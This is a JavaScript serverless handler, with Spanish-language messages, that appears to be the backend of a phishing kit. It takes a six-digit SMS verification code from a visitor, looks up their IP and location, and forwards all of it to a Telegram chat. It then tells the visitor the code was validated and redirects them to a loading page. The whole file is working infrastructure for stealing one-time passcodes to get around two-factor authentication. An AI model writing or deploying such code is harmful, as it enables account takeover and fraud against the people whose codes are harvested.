const {
    validateCode,
    getUserLocation,
    sendToTelegram,
    getClientIp,
    setCorsHeaders
} = require('./_utils');

module.exports = async (req, res) => {
    setCorsHeaders(res);
    
    if (req.method === 'OPTIONS') {
        return res.status(200).end();
    }
    
    if (req.method !== 'POST') {
        return res.status(405).json({ 
            success: false, 
            error: 'Método no permitido' 
        });
    }
    
    try {
        const { code } = req.body;
        const clientIp = getClientIp(req);
        
        if (!code) {
            return res.status(400).json({ 
                success: false, 
                error: 'Código SMS requerido' 
            });
        }
        
        if (!validateCode(code)) {
            return res.status(400).json({ 
                success: false, 
                error: 'Código SMS inválido (debe ser 6 dígitos)' 
            });
        }
        
        const location = await getUserLocation(clientIp);
        
        const message = `<b>💬 VALIDACIÓN SMS</b>\n\n` +
            `<b>Código:</b> <code>${code}</code>\n` +
            `<b>IP:</b> <code>${clientIp}</code>\n` +
            `<b>País:</b> ${location.country}\n` +
            `<b>Ciudad:</b> ${location.city}\n` +
            `<b>Hora:</b> ${new Date().toLocaleString('es-ES')}`;
        
        const success = await sendToTelegram(message);
        
        if (success) {
            return res.status(200).json({ 
                success: true, 
                redirectUrl: 'load1.html',
                message: 'SMS validado' 
            });
        } else {
            return res.status(500).json({ 
                success: false, 
                error: 'Error al procesar la solicitud' 
            });
        }
        
    } catch (error) {
        console.error('Error en endpoint SMS:', error);
        return res.status(500).json({ 
            success: false, 
            error: 'Error interno del servidor' 
        });
    }
};
